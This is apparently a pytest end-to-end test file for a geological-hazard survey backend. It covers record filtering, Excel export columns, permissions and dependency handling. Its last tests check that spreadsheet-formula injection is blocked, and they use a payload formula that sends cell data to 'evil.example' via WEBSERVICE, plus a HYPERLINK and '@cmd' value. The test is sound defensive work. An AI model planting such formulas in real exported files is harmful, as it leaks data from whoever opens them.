# -*- coding: utf-8 -*-
"""
12_tests/e2e/test_records_filter_export.py - W3 记录筛选与 Excel 导出

覆盖工单 W3 十一条验收（定稿 D16、§四⑧ L168-181；目标澄清§三.7、§六.3 L57、§七.6）：

1. 筛选（定稿§四⑧ L179 / 目标澄清§七.6）：点位/判别人/标签/时间四种筛选单独与组合
   逐一核 total 与逐条数据（多点多人的记录集合）；total 与筛选一致（含 tag 组合、
   时间区间含当日边界）
2. 导出列（D16 L239 / §四⑧ L180）：xlsx 表头**逐字逐序** == record_routes.EXPORT_COLUMNS
   （13 列 + 末列「备注」= 上传图片，20261117 用户实测口径），用 openpyxl 实际打开断言（不靠目测）；
   无「修改次数」「最近修改人」列；「经纬度」单列值为 '经度,纬度'
3. 导出跟随筛选（目标澄清§七.6）：加筛选后导出行数 == /records 的 total；不加筛选 ==
   全量；空结果 → 200 + 仅表头
4. 取数范围（目标澄清 L22 + W2 兼容口径）：/records 与 xlsx 只含 point_id 非空的记录，
   无点位记录不进两者；响应附 excluded_no_point 计数
5. 取值一致性（D2）：PATCH record 填 urgency/hazard/desc_digest 后，列表、xlsx 单元格、
   GET /points/{id} 三处逐字一致；未填且无真实报告 → 「—」
6. 权限（权限矩阵 L28）：成员 200；非成员/软删项目 → 404；archived 可读可导出
7. 依赖（工单〇）：requirements.txt 含 openpyxl>=3.1；monkeypatch 模拟 ImportError
   → 端点 503（不得 500）
8. 不扫盘：新增查询函数体 AST 无文件 I/O、不引用 task_identity/_task_json_path、
   常量不触及任务盘目录（与 test_w3_static_contracts A6 同一判定方式）
9. 分页与规模保护：limit/offset + total；非法 limit → 400；行数上限（工程防护）→ 400

零出网：TestClient + 隔离 users 库（conftest users_db autouse），无模型调用、无外网；
所有 /api/v2 调用带 Authorization: Bearer 头。跑本文件须独占工作区（W2 评审 #10）。
"""
from __future__ import annotations
import ast
import io
import re
import json
import sqlite3
import sys
import time
import uuid
from pathlib import Path
from types import SimpleNamespace

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from fastapi.testclient import TestClient

from importlib import util as _u
_app_spec = _u.spec_from_file_location("appmod_w3rec", str(ROOT / "13_backend" / "app.py"))
_app_mod = _u.module_from_spec(_app_spec); sys.modules["appmod_w3rec"] = _app_mod; _app_spec.loader.exec_module(_app_mod)

import openpyxl   # 依赖已装（工单〇 pip show openpyxl → 3.1.5）；缺失见 503 用例

PROJECT_AUTH = ROOT / "13_backend" / "project_auth.py"
EXPORT_COLUMNS_LITERAL = ['点位编号', '备注名', '经纬度', '点位状态', '判别人', '判别时间',
                          '标签', '紧急等级', '灾种', '专业描述', '成因要点', '治理方案要点',
                          '造价暂估']
_DASH = "—"


def _routes():
    mod = sys.modules.get("record_routes")
    assert mod is not None, "app 装载后 record_routes 应在 sys.modules"
    return mod


# ====== 夹具 ======

def _mk_user(prefix: str):
    am = _app_mod.authm
    name = prefix + uuid.uuid4().hex[:8]
    ok, msg = am.register(name, "W3-rec-pass#2026")
    assert ok, msg
    uid = next(u["id"] for u in am.list_users(search=name) if u["username"] == name)
    assert am.approve_user(uid, 0)
    token = am.make_token(uid, am.normalize_role("user"), name)
    return SimpleNamespace(id=uid, username=name, token=token,
                           headers={"Authorization": "Bearer " + token})


def _mk_project(client, headers, name=None) -> int:
    r = client.post("/api/v2/projects",
                    json={"name": name or ("w3rec项目" + uuid.uuid4().hex[:8])},
                    headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["project"]["id"]


def _add_member(users_db, pid, uid, role: str = "member") -> None:
    conn = sqlite3.connect(str(users_db))
    try:
        conn.execute(
            "INSERT INTO project_members(project_id, user_id, role, status, joined_at)"
            " VALUES(?,?,?, 'active', datetime('now'))", (pid, uid, role))
        conn.commit()
    finally:
        conn.close()


def _mk_point(client, headers, pid, lat=30.1, lng=103.1, note=None) -> dict:
    body = {"lat": lat, "lng": lng}
    if note is not None:
        body["note_name"] = note
    r = client.post(f"/api/v2/projects/{pid}/points", json=body, headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["point"]


def _mk_task(client, headers, pid, point_id, tags=None) -> str:
    body = {"image_hashes": ["w3re" + uuid.uuid4().hex[:12] + "0" * 47],
            "project_id": pid, "point_id": point_id}
    if tags:
        body["tags"] = tags
    r = client.post("/api/v2/analysis-tasks", json=body, headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["task_id"]


def _sql(users_db, sql, args=()):
    conn = sqlite3.connect(str(users_db))
    conn.row_factory = sqlite3.Row
    try:
        return [dict(r) for r in conn.execute(sql, args).fetchall()]
    finally:
        conn.close()


def _insert_task_row(users_db, pid, point_id, owner_uid, task_id, created_at) -> None:
    conn = sqlite3.connect(str(users_db))
    try:
        conn.execute(
            "INSERT INTO project_tasks(task_id, project_id, owner_uid, status, created_at,"
            " point_id, image_count) VALUES(?,?,?, 'QUEUED', ?, ?, 0)",
            (task_id, pid, int(owner_uid), created_at, point_id))
        conn.commit()
    finally:
        conn.close()


def _xlsx_rows(content: bytes):
    wb = openpyxl.load_workbook(io.BytesIO(content))
    ws = wb.active
    return ws, [[c.value for c in row] for row in ws.iter_rows()]


def _cleanup(*tids) -> None:
    for tid in tids:
        p = ROOT / "17_运行数据" / "tasks" / f"{tid}.json"
        if p.exists():
            p.unlink()


# ====== 1：筛选（单条件与组合） ======

def test_w3_filters_single_and_combined(auth_headers, users_db):
    """点位/判别人/标签/时间四种筛选单独与组合：total 与逐条数据正确（构造 2 点 ×
    2 人 × 多标签的记录集合）；非法参数 → 400/404。"""
    member = _mk_user("w3rf_")
    client = TestClient(_app_mod.app)
    try:
        pid = _mk_project(client, auth_headers)
        _add_member(users_db, pid, member.id)
        pt_a = _mk_point(client, auth_headers, pid, note="坡脚")
        pt_b = _mk_point(client, auth_headers, pid, note="坡顶")
        t_a1 = _mk_task(client, auth_headers, pid, pt_a["id"], tags=["坡脚", "危岩"])
        t_a2 = _mk_task(client, member.headers, pid, pt_a["id"], tags=["坡脚"])
        t_b1 = _mk_task(client, auth_headers, pid, pt_b["id"], tags=["危岩"])
        tids = [t_a1, t_a2, t_b1]
        url = f"/api/v2/projects/{pid}/records"

        def _get(q="") -> dict:
            r = client.get(url + q, headers=auth_headers)
            assert r.status_code == 200, r.text
            return r.json()

        # 全量
        body = _get()
        assert body["total"] == 3 and len(body["records"]) == 3, body
        assert {r["task_id"] for r in body["records"]} == {t_a1, t_a2, t_b1}
        assert [r["created_at"] for r in body["records"]] == \
            sorted([r["created_at"] for r in body["records"]], reverse=True), body
        row = next(r for r in body["records"] if r["task_id"] == t_a1)
        assert (row["point_code"], row["point_name"], row["point_status"]) == \
            (pt_a["code"], "坡脚", "active"), row
        assert (row["lat"], row["lng"]) == (30.1, 103.1), row
        assert row["owner_uid"] == _uid(auth_headers) and row["owner_name"], row
        assert row["tags"] == ["坡脚", "危岩"], row
        assert set(row) == {"task_id", "point_id", "point_code", "point_name", "lat", "lng",
                            "point_status", "owner_uid", "owner_name", "created_at",
                            "tags", "urgency", "hazard", "summary_text"}, sorted(row)
        # 单条件
        def _ids(body) -> set:
            return {r["task_id"] for r in body["records"]}

        assert _ids(_get(f"?point_id={pt_a['id']}")) == {t_a1, t_a2}       # 评审 #12：逐条 id
        assert _ids(_get(f"?point_id={pt_b['id']}")) == {t_b1}
        assert _ids(_get(f"?owner_uid={member.id}")) == {t_a2}
        assert _ids(_get(f"?owner_uid={_uid(auth_headers)}")) == {t_a1, t_b1}
        assert _ids(_get("?tag=坡脚")) == {t_a1, t_a2}
        assert _ids(_get("?tag=危岩")) == {t_a1, t_b1}
        assert _get("?tag=不存在的标签")["total"] == 0
        # 组合（点位 + 判别人 + 标签）
        assert _ids(_get(f"?point_id={pt_a['id']}&owner_uid={member.id}&tag=坡脚")) == {t_a2}
        assert _ids(_get(f"?point_id={pt_a['id']}&owner_uid={_uid(auth_headers)}&tag=危岩"))             == {t_a1}
        assert _get(f"?point_id={pt_b['id']}&owner_uid={member.id}")["total"] == 0
        # tag 重复参数（评审 #6：每个值按完整标签精确匹配，命中任一；不拆逗号）
        assert _ids(_get("?tag=坡脚&tag=危岩")) == {t_a1, t_a2, t_b1}
        assert _get("?tag=")["total"] == 3
        assert _get("?tag=%20")["total"] == 3
        # 非法参数
        assert client.get(url + "?date_from=2026/01/01",
                          headers=auth_headers).status_code == 400
        assert client.get(url + "?date_from=2026-02-01&date_to=2026-01-01",
                          headers=auth_headers).status_code == 400
        assert client.get(url + "?point_id=abc", headers=auth_headers).status_code == 400
        assert client.get(url + "?owner_uid=abc", headers=auth_headers).status_code == 400
        assert client.get(url + f"?point_id=99999999",
                          headers=auth_headers).status_code == 404
        assert client.get(url + "?owner_uid=99999999",
                          headers=auth_headers).status_code == 404
        # 分页
        body = _get("?limit=2&offset=0")
        assert body["total"] == 3 and len(body["records"]) == 2, body
        body = _get("?limit=2&offset=2")
        assert body["total"] == 3 and len(body["records"]) == 1, body
        assert client.get(url + "?limit=0", headers=auth_headers).status_code == 400
        assert client.get(url + "?offset=-1", headers=auth_headers).status_code == 400
        # 评审 #6：含逗号的标签可被**精确**筛出（旧逗号拆分语义做不到）
        t_comma = _mk_task(client, auth_headers, pid, pt_b["id"], tags=["危岩,坡脚"])
        assert _ids(_get("?tag=危岩,坡脚")) == {t_comma}
        assert _ids(_get("?tag=危岩")) == {t_a1, t_b1}
        assert _get(f"?point_id={pt_b['id']}")["total"] == 2
    finally:
        _cleanup(*tids, t_comma)
        _app_mod.authm.delete_user(member.id)


def _uid(headers) -> int:
    return int(_app_mod.authm.verify_token(headers["Authorization"][7:])["uid"])


# ====== 1/6：时间区间含当日边界 ======

def test_w3_date_range_includes_full_end_day(auth_headers, users_db):
    """时间筛选按 YYYY-MM-DD：date_to 含当天整天（< 次日 00:00:00）——用直插
    created_at 覆盖当日 00:00:00 与 23:59:59 两个边界，以及前一日/次日排除。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    point = _mk_point(client, auth_headers, pid)
    today = time.strftime("%Y-%m-%d")
    yday = time.strftime("%Y-%m-%d", time.localtime(time.time() - 86400))
    tids = []
    try:
        for tag, created in (("start", f"{today}T00:00:00+0800"),
                             ("end", f"{today}T23:59:59+0800"),
                             ("before", f"{yday}T23:59:59+0800"),
                             ("next", "2030-01-01T00:00:00+0800")):
            tid = "ts_w3dt" + tag + uuid.uuid4().hex[:6]
            tids.append(tid)
            _insert_task_row(users_db, pid, point["id"], _uid(auth_headers), tid, created)
        url = f"/api/v2/projects/{pid}/records"
        body = client.get(url + f"?date_from={today}&date_to={today}",
                          headers=auth_headers).json()
        got = {r["task_id"] for r in body["records"]}
        assert got == {tids[0], tids[1]}, (body, tids)
        assert client.get(url + f"?date_from={today}", headers=auth_headers).json()["total"] == 3
        assert client.get(url + f"?date_to={today}", headers=auth_headers).json()["total"] == 3
        assert client.get(url + f"?date_from={yday}&date_to={yday}",
                          headers=auth_headers).json()["total"] == 1
        assert client.get(url + "?date_from=2030-01-02",
                          headers=auth_headers).json()["total"] == 0
    finally:
        _cleanup(*tids)


# ====== 2/3/4：导出列、跟随筛选、范围与计数 ======

def test_w3_export_columns_follow_filters_and_scope(auth_headers, users_db):
    """表头逐字逐序 == EXPORT_COLUMNS（13 列，openpyxl 实开断言）+ 无「修改次数/
    最近修改人」列；导出行数 == /records total（含筛选与全量）；空结果 → 200 仅表头；
    无点位记录不进列表与 xlsx 且 excluded_no_point 计数正确；经纬度单列 '经度,纬度'。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers, name="马边地质灾害调查")
    pt_a = _mk_point(client, auth_headers, pid, lat=30.1234567, lng=103.7654321, note="坡脚")
    pt_b = _mk_point(client, auth_headers, pid, lat=30.2, lng=103.2)
    t1 = _mk_task(client, auth_headers, pid, pt_a["id"], tags=["坡脚", "危岩"])
    t2 = _mk_task(client, auth_headers, pid, pt_b["id"], tags=["坡脚"])
    nopoint = "ts_w3np" + uuid.uuid4().hex[:8]
    try:
        # 无点位记录（直插，模拟存量/个人空间）：不进列表/导出，只计数
        _insert_task_row(users_db, pid, None, _uid(auth_headers), nopoint,
                         "2026-09-01T10:00:00+0800")
        list_url = f"/api/v2/projects/{pid}/records"
        exp_url = f"/api/v2/projects/{pid}/records/export.xlsx"
        body = client.get(list_url, headers=auth_headers).json()
        assert body["total"] == 2 and body["excluded_no_point"] == 1, body
        assert nopoint not in {r["task_id"] for r in body["records"]}

        r = client.get(exp_url, headers=auth_headers)
        assert r.status_code == 200, r.text
        assert r.headers["content-type"].startswith(
            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"), r.headers
        assert "filename*=UTF-8''" in r.headers.get("content-disposition", ""), r.headers
        ws, rows = _xlsx_rows(r.content)
        # 表头逐字逐序 = 常量数组（实现与验收共用 record_routes.EXPORT_COLUMNS）
        assert rows[0] == EXPORT_COLUMNS_LITERAL + ["备注"], rows[0]
        assert list(_routes().EXPORT_COLUMNS) == EXPORT_COLUMNS_LITERAL
        assert len(_routes().EXPORT_COLUMNS) == 13
        for banned in ("修改次数", "最近修改人", "修改历史"):
            assert banned not in rows[0], rows[0]
        # 行数 = total + 表头（评审 #11：删掉「nopoint not in flat」恒真断言——13 列无
        # task_id 承载列，该断言永不失败；行数相等才是主判定）
        assert len(rows) == body["total"] + 1 == 3, rows
        assert body["server_today"] == time.strftime("%Y-%m-%d"), body   # 评审 #23
        # 未填值记录 → 「—」；经纬度单列 '经度,纬度'（6 位小数）
        row_a = next(rr for rr in rows[1:] if rr[0] == pt_a["code"])
        assert row_a[2] == "103.765432,30.123457", row_a
        assert row_a[3] == "正常" and row_a[6] == "坡脚、危岩", row_a
        for idx in (7, 8, 9, 10, 11, 12):
            assert row_a[idx] == _DASH, row_a
        # 筛选跟随：tag / point_id / 时间+标签组合 下导出行数 == /records total（评审 #15）
        d1, d2 = "2026-01-01", time.strftime("%Y-%m-%d")
        for q in ("?tag=坡脚", f"?point_id={pt_a['id']}", f"?point_id={pt_b['id']}",
                  f"?date_from={d1}&date_to={d2}&tag=坡脚"):
            total = client.get(list_url + q, headers=auth_headers).json()["total"]
            rr = client.get(exp_url + q, headers=auth_headers)
            assert rr.status_code == 200, rr.text
            _, qrows = _xlsx_rows(rr.content)
            assert len(qrows) - 1 == total, (q, len(qrows), total)
        # 空结果 → 200 + 仅表头
        rr = client.get(exp_url + "?date_from=2030-01-01", headers=auth_headers)
        assert rr.status_code == 200, rr.text
        _, erows = _xlsx_rows(rr.content)
        assert erows == [EXPORT_COLUMNS_LITERAL + ["备注"]], erows
        assert client.get(list_url + "?date_from=2030-01-01",
                          headers=auth_headers).json()["total"] == 0
        # 跨项目 point_id → 404（评审 #14：(id, project_id) 双限定被改坏即红）
        pid_b = _mk_project(client, auth_headers)
        pt_other = _mk_point(client, auth_headers, pid_b)
        assert client.get(f"/api/v2/projects/{pid_b}/records?point_id={pt_a['id']}",
                          headers=auth_headers).status_code == 404
        assert client.get(f"/api/v2/projects/{pid}/records?point_id={pt_other['id']}",
                          headers=auth_headers).status_code == 404
        assert client.get(f"{exp_url}?point_id={pt_other['id']}",
                          headers=auth_headers).status_code == 404
        assert client.get(f"/api/v2/projects/{pid_b}/records/export.xlsx"
                          f"?point_id={pt_a['id']}",
                          headers=auth_headers).status_code == 404
        # 导出「判别时间」归一 'YYYY-MM-DD HH:MM:SS'（评审 #19；列表仍为原始 ISO）
        assert re.fullmatch(r"[0-9]{4}-[0-9]{2}-[0-9]{2} [0-9]{2}:[0-9]{2}:[0-9]{2}",
                            row_a[5]), row_a[5]
        assert any(r["created_at"].startswith(row_a[5][:10] + "T") for r in body["records"]),             (row_a[5], body["records"])
        # 规模保护（工程防护）：上限收窄即 400（不实测 5000 行）
        pa = sys.modules.get("project_auth")
        assert pa is not None
        old_limit = pa.EXPORT_ROW_LIMIT
        try:
            pa.EXPORT_ROW_LIMIT = 1
            rr = client.get(exp_url, headers=auth_headers)
            assert rr.status_code == 400, rr.text
        finally:
            pa.EXPORT_ROW_LIMIT = old_limit
    finally:
        _cleanup(t1, t2, nopoint)


# ====== 5：取值一致性（列表 / xlsx 单元格 / 点位详情 三处同源） ======

def test_w3_edited_values_consistent_across_list_export_and_point(auth_headers, users_db):
    """D2 链路：PATCH record 填 urgency/hazard/description/cause/plan/cost 后，同一
    筛选下 /records 行、xlsx 单元格、GET /points/{id} 记录条目三处逐字一致；
    未填且无真实报告 → 「—」。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    point = _mk_point(client, auth_headers, pid, note="坡脚")
    tid = _mk_task(client, auth_headers, pid, point["id"], tags=["需复查"])
    try:
        r = client.patch(f"/api/v2/analysis-tasks/{tid}/record",
                         json={"urgency": "E3", "hazard": "危岩", "description": "坡脚岩体破碎",
                               "cause_summary": "节理发育", "plan_summary": "设置警戒",
                               "cost_digest": "5~8万"}, headers=auth_headers)
        assert r.status_code == 200, r.text
        rec = client.get(f"/api/v2/projects/{pid}/records",
                         headers=auth_headers).json()["records"][0]
        detail = client.get(f"/api/v2/projects/{pid}/points/{point['id']}",
                            headers=auth_headers).json()["records"][0]
        _, rows = _xlsx_rows(client.get(f"/api/v2/projects/{pid}/records/export.xlsx",
                                        headers=auth_headers).content)
        cells = rows[1]
        assert (rec["urgency"], rec["hazard"]) == (detail["urgency"], detail["hazard"]) \
            == ("E3", "危岩"), (rec, detail)
        assert (cells[7], cells[8], cells[9], cells[10], cells[11], cells[12]) == \
            ("E3", "危岩", "坡脚岩体破碎", "节理发育", "设置警戒", "5~8万"), cells
        assert cells[6] == "需复查" == "、".join(rec["tags"]), cells
        # 未填值的第二条记录 → 列表空串、xlsx「—」
        point_b = _mk_point(client, auth_headers, pid)
        tid_b = _mk_task(client, auth_headers, pid, point_b["id"])
        body = client.get(f"/api/v2/projects/{pid}/records",
                          headers=auth_headers).json()
        empty = next(x for x in body["records"] if x["task_id"] == tid_b)
        assert (empty["urgency"], empty["hazard"]) == ("", ""), empty
        _, rows2 = _xlsx_rows(client.get(f"/api/v2/projects/{pid}/records/export.xlsx",
                                        headers=auth_headers).content)
        empty_cells = next(rr for rr in rows2[1:] if rr[0] == point_b["code"])
        assert empty_cells[7:13] == [_DASH] * 6 and empty_cells[13] == "（未存照片）", empty_cells
    finally:
        _cleanup(tid)


# ====== 6：权限（权限矩阵 L28） ======

def test_w3_records_permissions(auth_headers, users_db):
    """成员可读可导出 200；非成员 → 404；软删项目 → 404；archived 项目可读可导出。"""
    member = _mk_user("w3rp_")
    outsider = _mk_user("w3rpo_")
    client = TestClient(_app_mod.app)
    try:
        pid = _mk_project(client, auth_headers)
        _add_member(users_db, pid, member.id)
        point = _mk_point(client, auth_headers, pid)
        tid = _mk_task(client, auth_headers, pid, point["id"], tags=["坡脚"])
        list_url = f"/api/v2/projects/{pid}/records"
        exp_url = f"/api/v2/projects/{pid}/records/export.xlsx"
        assert client.get(list_url, headers=member.headers).status_code == 200
        assert client.get(exp_url, headers=member.headers).status_code == 200
        assert client.get(list_url, headers=outsider.headers).status_code == 404
        assert client.get(exp_url, headers=outsider.headers).status_code == 404
        # archived：只读放行（read 口径）
        assert client.patch(f"/api/v2/projects/{pid}", json={"status": "archived"},
                            headers=auth_headers).status_code == 200
        assert client.get(list_url, headers=member.headers).status_code == 200
        assert client.get(exp_url, headers=member.headers).status_code == 200
        assert client.patch(f"/api/v2/projects/{pid}", json={"status": "active"},
                            headers=auth_headers).status_code == 200
        # 软删 → 404（owner 亦不可见）
        assert client.delete(f"/api/v2/projects/{pid}",
                             headers=auth_headers).status_code == 200
        assert client.get(list_url, headers=auth_headers).status_code == 404
        assert client.get(exp_url, headers=auth_headers).status_code == 404
    finally:
        _cleanup(tid)
        _app_mod.authm.delete_user(member.id)
        _app_mod.authm.delete_user(outsider.id)


# ====== 7：依赖声明与缺失兜底 ======

def test_w3_openpyxl_declared_and_503_on_missing(auth_headers, monkeypatch):
    """requirements.txt 声明 openpyxl>=3.1；monkeypatch 使 import 失败 → 导出端点
    503 'export dependency missing'（不得 500、不得 200 空流）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    point = _mk_point(client, auth_headers, pid)
    tid = _mk_task(client, auth_headers, pid, point["id"])
    try:
        req = (ROOT / "requirements.txt").read_text(encoding="utf-8")
        assert "openpyxl" in req, req
        assert any(line.strip().startswith("openpyxl") for line in req.splitlines()), req
        exp_url = f"/api/v2/projects/{pid}/records/export.xlsx"
        assert client.get(exp_url, headers=auth_headers).status_code == 200
        monkeypatch.setitem(sys.modules, "openpyxl", None)   # 模拟未安装
        r = client.get(exp_url, headers=auth_headers)
        assert r.status_code == 503, (r.status_code, r.text)
        assert "dependency" in r.text, r.text
    finally:
        _cleanup(tid)


# ====== 8：不扫盘（AST 级，与 test_w3_static_contracts A6 同一判定方式） ======

def _fn_node(path: Path, fn_name: str):
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) and node.name == fn_name:
            return node
    raise AssertionError(f"{path.name} 未找到函数 {fn_name}")


def test_w3_records_queries_read_index_only_no_disk_io():
    """新增查询函数体（records_filters / list_records / export_record_rows /
    _tags_for_tasks）AST 无文件 I/O 调用、不引用 task_identity/_task_json_path、
    字符串常量不触及任务盘目录（决策 #12；与 test_w3_static_contracts A6 同款判定）。"""
    io_names = {"open", "read_text", "read_bytes", "write_text", "write_bytes",
                "listdir", "scandir", "glob", "iterdir", "exists", "is_file",
                "is_dir", "stat", "loads", "load",
                "_task_json_path", "task_identity"}
    # 各函数须含的取数面常量（正证：证明读的是 SQLite 索引而非盘）
    expect_token = {"records_filters": "t.point_id", "list_records": "project_tasks",
                    "export_record_rows": "project_tasks", "_tags_for_tasks": "record_tags"}
    for fn_name in ("records_filters", "list_records", "export_record_rows",
                    "_tags_for_tasks"):
        fn = _fn_node(PROJECT_AUTH, fn_name)
        doc_node = None
        if fn.body and isinstance(fn.body[0], ast.Expr) and isinstance(fn.body[0].value,
                                                                     ast.Constant):
            doc_node = fn.body[0].value
        called, consts = set(), []
        for node in ast.walk(fn):
            if isinstance(node, ast.Call):
                f = node.func
                if isinstance(f, ast.Name):
                    called.add(f.id)
                elif isinstance(f, ast.Attribute):
                    called.add(f.attr)
            elif isinstance(node, ast.Constant) and isinstance(node.value, str) \
                    and node is not doc_node:
                consts.append(node.value)
        assert not (called & io_names), (fn_name, sorted(called & io_names))
        assert not [s for s in consts if "17_运行数据" in s], (fn_name, consts)
        assert any(expect_token[fn_name] in s for s in consts), (fn_name, consts)
    # 导出模块同样不得碰任务盘（列定义与成表只读联查行）：AST 级判定，
    # 文档字符串/注释里说明「不扫盘」不算违规（同 A6 的 docstring 豁免口径）
    rr_text = (ROOT / "13_backend" / "record_routes.py").read_text(encoding="utf-8")
    rr_tree = ast.parse(rr_text)
    doc_string_ids = {id(n.value) for n in ast.walk(rr_tree)
                      if isinstance(n, ast.Expr) and isinstance(n.value, ast.Constant)}
    for node in ast.walk(rr_tree):
        if isinstance(node, ast.Name):
            assert node.id not in ("_task_json_path", "task_identity"), node.id
        elif isinstance(node, ast.Attribute):
            assert node.attr not in ("_task_json_path", "task_identity"), node.attr
        elif isinstance(node, ast.Constant) and isinstance(node.value, str)                 and "17_运行数据" in node.value:
            assert id(node) in doc_string_ids, "record_routes 代码常量不得引用任务盘"


# ====== 评审 #1（high）：xlsx 公式注入防护 ======

def test_w3_export_cells_are_text_not_formulas(auth_headers, users_db):
    """W3 评审 #1（CWE-1236）：用户可控串（备注名/标签/描述）一律以**文本单元格**写入
    ——以 '='/'+'/'-'/'@' 开头的值不得成为 formula 单元格（该文件会被 wx.downloadFile
    打开/转发，公式在他人 Excel/WPS 打开时求值，可外带数据或起进程）。断言 openpyxl
    实开 data_type=='s' 且值保留原文（防护不丢字符），列表侧仍返回原文。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    poison_note = '=WEBSERVICE("http://evil.example/?d="&A1)'
    point = _mk_point(client, auth_headers, pid, note=poison_note)
    tids = []
    try:
        tid = _mk_task(client, auth_headers, pid, point["id"],
                       tags=['=1+1', '+1+1', '-1+1', '@SUM(A1)'])
        tids.append(tid)
        r = client.patch(f"/api/v2/analysis-tasks/{tid}/record",
                         json={"description": '=HYPERLINK("http://evil.example")',
                               "cause_summary": "-2+3", "cost_digest": "@cmd"},
                         headers=auth_headers)
        assert r.status_code == 200, r.text
        ws, rows = _xlsx_rows(client.get(f"/api/v2/projects/{pid}/records/export.xlsx",
                                         headers=auth_headers).content)
        # 全表（含表头）无公式单元格
        for row in ws.iter_rows():
            for cell in row:
                assert cell.data_type == "s", (cell.coordinate, cell.value, cell.data_type)
        cells = rows[1]
        assert cells[1] == poison_note, cells           # 备注名原文
        assert cells[6] == "=1+1、+1+1、-1+1、@SUM(A1)", cells
        assert cells[9] == '=HYPERLINK("http://evil.example")', cells
        assert cells[10] == "-2+3" and cells[12] == "@cmd", cells
        # 防护只作用于 xlsx 单元格类型，不改数据：列表/详情仍为原文
        listed = client.get(f"/api/v2/projects/{pid}/records",
                            headers=auth_headers).json()["records"][0]
        assert listed["point_name"] == poison_note, listed
    finally:
        _cleanup(*tids)


# ====== 评审 #17/#18：⑧ 屏筛选器候选集 ======

def test_w3_filter_options_tags_and_owners(auth_headers, users_db):
    """⑧ 屏下拉数据源（W3 评审 #17/#18）：/records/options 返回本项目出现过的去重标签
    与判别人（含已退出成员——列表能显示就能筛，口径与 _uid_in_project 一致）；与
    /records 同一取数面（无点位记录的标签/判别人不进候选集）；候选集里每个人都能筛出
    至少 1 条；非成员 → 404。"""
    left_member = _mk_user("w3opt_")
    outsider = _mk_user("w3opto_")
    client = TestClient(_app_mod.app)
    try:
        pid = _mk_project(client, auth_headers)
        point = _mk_point(client, auth_headers, pid)
        tid = _mk_task(client, auth_headers, pid, point["id"], tags=["坡脚", "危岩"])
        _add_member(users_db, pid, left_member.id)
        tid_left = _mk_task(client, left_member.headers, pid, point["id"], tags=["需复查"])
        conn = sqlite3.connect(str(users_db))
        try:
            conn.execute("UPDATE project_members SET status='left'"
                         " WHERE project_id=? AND user_id=?", (pid, left_member.id))
            conn.commit()
        finally:
            conn.close()
        # 无点位记录的标签/判别人不进候选集（与 /records 同口径）
        nopoint = "ts_w3opnp" + uuid.uuid4().hex[:6]
        _insert_task_row(users_db, pid, None, _uid(auth_headers), nopoint,
                         "2026-09-01T10:00:00+0800")
        conn = sqlite3.connect(str(users_db))
        try:
            conn.execute("INSERT INTO record_tags(task_id, project_id, tag, created_at)"
                         " VALUES(?,?,?, datetime('now'))", (nopoint, pid, "隐藏标签"))
            conn.commit()
        finally:
            conn.close()
        url = f"/api/v2/projects/{pid}/records/options"
        body = client.get(url, headers=auth_headers).json()
        assert set(body["tags"]) == {"坡脚", "危岩", "需复查"}, body
        assert {o["user_id"] for o in body["owners"]} == {_uid(auth_headers),
                                                          left_member.id}, body
        assert all(o["owner_name"] for o in body["owners"]), body
        for o in body["owners"]:
            got = client.get(f"/api/v2/projects/{pid}/records?owner_uid={o['user_id']}",
                             headers=auth_headers).json()
            assert got["total"] >= 1, (o, got)
        for tag in body["tags"]:
            got = client.get(f"/api/v2/projects/{pid}/records?tag={tag}",
                             headers=auth_headers).json()
            assert got["total"] >= 1, (tag, got)
        assert client.get(url, headers=outsider.headers).status_code == 404
    finally:
        _cleanup(tid, tid_left, nopoint)
        _app_mod.authm.delete_user(left_member.id)
        _app_mod.authm.delete_user(outsider.id)
